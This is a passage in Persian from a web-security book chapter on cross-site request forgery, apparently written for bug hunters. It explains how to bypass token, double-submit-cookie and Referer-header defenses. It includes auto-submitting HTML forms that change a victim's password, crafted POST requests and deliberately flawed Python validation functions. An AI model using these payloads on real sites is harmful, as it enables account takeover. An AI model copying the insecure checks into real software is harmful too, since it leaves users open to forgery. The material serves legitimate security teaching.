~~~text

<html>
<form method="POST" action="https://email.example.com/password_change" id"csrf-form">
<input type="text" name="new_password" value="abc123">
<input type="text" name="csrf_token" value="">
<input type='submit' value="Submit">

~~~

جعل درخواست میان‌سایتی ۱۶۵ فصل ۹

<!-- source-page:192 -->

~~~text

</form>
<script>document.getElementById("csrf-form").submit();</script>
</html>

~~~

حذف پارامتر توکن یا فرستادن توکن خالی اغلب جواب می‌دهد، چون خطای رایجی در منطق برنامه است. گاهی برنامه‌ها اعتبار توکن را فقط در صورتی بررسی می‌کنند که توکن وجود داشته باشد یا پارامتر توکن خالی نباشد. سازوکار اعتبارسنجی یک برنامهٔ ناامن ممکن است تقریباً چنین باشد:

~~~text

def validate_token():
1 if (request.csrf_token == session.csrf_token):
pass
else:
2 throw_error("CSRF token incorrect. Request rejected.")
[...]
def process_state_changing_action():
if request.csrf_token:
validate_token()
3 execute_action()

~~~

این قطعه‌کد Python ابتدا بررسی می‌کند که آیا توکن CSRF وجود دارد یا نه ۱. اگر وجود داشته باشد، کد اعتبارسنجی توکن را ادامه می‌دهد. اگر توکن معتبر باشد، اجرای کد ادامه می‌یابد. اگر نامعتبر باشد، اجرای کد متوقف می‌شود و خطا می‌دهد ۲. اما اگر توکن وجود نداشته باشد، کد از اعتبارسنجی می‌گذرد و بی‌درنگ سراغ اجرای کنش می‌رود ۳. در این حالت، فرستادن درخواست بدون توکن یا با مقدار خالی برای توکن ممکن است باعث شود سرور اصلاً برای اعتبارسنجی توکن تلاشی نکند.

همچنین می‌توانید درخواست را با توکن CSRF نشست دیگری بفرستید. این روش جواب می‌دهد چون بعضی برنامه‌ها شاید فقط معتبر بودن توکن را بررسی کنند، بی‌آنکه تأیید کنند توکن متعلق به کاربر فعلی است. فرض کنید توکن قربانی 871caef0757a4ac9691aceb9aad8b65b و توکن شما YOUR_TOKEN باشد. با اینکه به‌دست‌آوردن توکن قربانی دشوار است، توکن خودتان را به‌آسانی می‌توانید بگیرید؛ پس به‌جای توکن معتبر، توکن خودتان را بفرستید. اگر نمی‌خواهید از توکن‌های خود استفاده کنید، می‌توانید حساب آزمایشی دیگری بسازید تا توکن تولید کند. برای مثال، کد بهره‌برداری‌تان می‌تواند چنین باشد:

~~~text

POST /password_change
Host: email.example.com
Cookie: session_cookie=YOUR_SESSION_COOKIE
(POST request body)
new_password=abc123&csrf_token=YOUR_TOKEN

~~~

منطق معیوب برنامه ممکن است چیزی شبیه این باشد:

~~~text

def validate_token():
if request.csrf_token:
1 if (request.csrf_token in valid_csrf_tokens):
pass

~~~


<!-- source-page:193 -->

~~~text

else:
throw_error("CSRF token incorrect. Request rejected.")
[...]
def process_state_changing_action():
validate_token()
2 execute_action()

~~~

کد Python در اینجا ابتدا توکن CSRF را اعتبارسنجی می‌کند. اگر توکن در فهرست توکن‌های معتبر فعلی باشد ۱، اجرای کد ادامه پیدا می‌کند و کنش تغییردهندهٔ وضعیت اجرا می‌شود ۲. در غیر این صورت، خطایی تولید می‌شود و اجرای برنامه متوقف می‌ماند. اگر وضعیت چنین باشد، می‌توانید توکن CSRF خودتان را در درخواست مخرب بگذارید!

## دور زدن توکن‌های CSRF با ارسال دوگانه

سایت‌ها معمولاً از کوکی ارسال دوگانه نیز برای دفاع در برابر CSRF استفاده می‌کنند. در این روش، درخواست تغییردهندهٔ وضعیت همان توکن تصادفی را هم به شکل کوکی و هم به شکل پارامتر درخواست در بر دارد و سرور بررسی می‌کند که دو مقدار برابر باشند. اگر مقدارها یکی باشند، درخواست معتبر شناخته می‌شود؛ در غیر این صورت، برنامه آن را رد می‌کند. برای مثال، درخواست زیر معتبر شناخته می‌شود، چون csrf_token در کوکی‌های کاربر با csrf_token در پارامتر درخواست POST مطابقت دارد:

~~~text

POST /password_change
Host: email.example.com
Cookie: session_cookie=YOUR_SESSION_COOKIE; csrf_token=871caef0757a4ac9691aceb9aad8b65b
(POST request body)
new_password=abc123&csrf_token=871caef0757a4ac9691aceb9aad8b65b

~~~

اما درخواست بعدی رد می‌شود. توجه کنید که csrf_token در کوکی‌های کاربر با csrf_token در پارامتر درخواست POST تفاوت دارد. در سامانهٔ اعتبارسنجی توکن با ارسال دوگانه، معتبر بودن خود توکن‌ها اهمیتی ندارد. سرور فقط بررسی می‌کند توکن موجود در کوکی با توکن پارامترهای درخواست یکی باشد:

~~~text

POST /password_change
Host: email.example.com
Cookie: session_cookie=YOUR_SESSION_COOKIE; csrf_token=1aceb9aad8b65b871caef0757a4ac969
(POST request body)
new_password=abc123&csrf_token=871caef0757a4ac9691aceb9aad8b65b

~~~

اگر برنامه برای دفاع CSRF از کوکی‌های ارسال دوگانه استفاده کند، احتمالاً توکن‌های معتبر را در سمت سرور ثبت نمی‌کند. اگر سرور توکن CSRF را در سمت سرور ثبت می‌کرد، می‌توانست هنگام دریافت توکن آن را اعتبارسنجی کند و در وهلهٔ اول دیگر نیازی به کوکی‌های ارسال دوگانه نبود.

جعل درخواست میان‌سایتی ۱۶۷ فصل ۹

<!-- source-page:194 -->

سرور هیچ راهی برای دانستن اینکه توکنی که دریافت کرده واقعاً معتبر است ندارد؛ فقط بررسی می‌کند توکن کوکی و توکن بدنهٔ درخواست یکی باشند. به بیان دیگر، درخواست زیر که مقدار جعلی یکسانی را هم برای کوکی و هم برای پارامتر درخواست می‌فرستد، معتبر شناخته می‌شود:

~~~text

POST /password_change
Host: email.example.com
Cookie: session_cookie=YOUR_SESSION_COOKIE; csrf_token=not_a_real_token
(POST request body)
new_password=abc123&csrf_token=not_a_real_token

~~~

معمولاً نباید بتوانید کوکی‌های کاربر دیگری را تغییر دهید. اما اگر راهی پیدا کنید که مرورگر قربانی یک کوکی جعلی بفرستد، قادر خواهید بود CSRF را اجرا کنید.

این حمله دو گام دارد: نخست، با روش تثبیت نشست مرورگر قربانی را وادار می‌کنید هر مقداری را که انتخاب می‌کنید به‌عنوان کوکی توکن CSRF ذخیره کند. تثبیت نشست حمله‌ای است که به مهاجمان امکان می‌دهد کوکی‌های نشست قربانی را انتخاب کنند. در این کتاب دربارهٔ تثبیت نشست صحبت نمی‌کنیم، اما می‌توانید درباره‌اش در Wikipedia بخوانید (https://en.wikipedia.org/wiki/Session_fixation). سپس CSRF را با همان توکن CSRFای اجرا می‌کنید که برای کوکی انتخاب کرده‌اید.

## دور زدن بررسی سرآیند Referer برای CSRF

اگر سایت هدف به‌جای استفاده از توکن‌های CSRF، سرآیند Referer را بررسی کند چه؟ ممکن است سرور تأیید کند که سرآیند Referer همراه درخواست تغییردهندهٔ وضعیت، بخشی از دامنه‌های مجاز وب‌سایت باشد. اگر چنین باشد، سایت درخواست را اجرا می‌کند؛ در غیر این صورت، درخواست را جعلی می‌داند و رد می‌کند. برای دورزدن این نوع محافظت چه کاری می‌توانید انجام دهید؟

ابتدا حذف سرآیند Referer را امتحان کنید. مانند فرستادن توکن خالی، گاهی برای دورزدن بررسی Referer کافی است اصلاً Referer نفرستید. برای حذف سرآیند Referer، یک برچسب <meta> به صفحه‌ای اضافه کنید که فرم درخواستتان را میزبانی می‌کند:

~~~text

<html>
<meta name="referrer" content="no-referrer">
<form method="POST" action="https://email.example.com/password_change" id="csrf-form">
<input type="text" name="new_password" value="abc123">
<input type='submit' value="Submit">
</form>
<script>document.getElementById("csrf-form").submit();</script>
</html>

~~~

این برچسب <meta> مشخصاً به مرورگر می‌گوید که سرآیند Referer را در درخواست HTTP حاصل درج نکند.

منطق معیوب برنامه ممکن است چنین باشد:

~~~text

def validate_referer():
if (request.referer in allowlisted_domains):

~~~


<!-- source-page:195 -->

~~~text

pass
else:
throw_error("Referer incorrect. Request rejected.")
[...]
def process_state_changing_action():
if request.referer:
validate_referer()
execute_action()

~~~

از آنجا که برنامه سرآیند Referer را فقط در صورت وجود اعتبارسنجی می‌کند، کافی است کاری کنید مرورگر قربانی سرآیند Referer را حذف کند تا محافظت CSRF وب‌سایت را با موفقیت دور بزنید!

همچنین می‌توانید بررسی منطقی‌ای را دور بزنید که برای اعتبارسنجی URL مربوط به Referer به کار می‌رود. فرض کنید برنامه رشتهٔ "example.com" را در URL مربوط به Referer جست‌وجو می‌کند و اگر URL این رشته را در بر داشته باشد، درخواست را معتبر می‌داند؛ در غیر این صورت، درخواست را رد می‌کند:

~~~text

def validate_referer():
if request.referer:
if ("example.com" in request.referer):
pass
else:
throw_error("Referer incorrect. Request rejected.")
[...]
def process_state_changing_action():
validate_referer()
execute_action()

~~~

در این حالت، می‌توانید بررسی Referer را با قراردادن نام دامنهٔ قربانی در URL مربوط به Referer به شکل زیردامنه دور بزنید. برای این کار زیردامنه‌ای با نام دامنهٔ قربانی بسازید و HTML مخرب را روی آن میزبانی کنید. درخواست شما چنین خواهد بود:
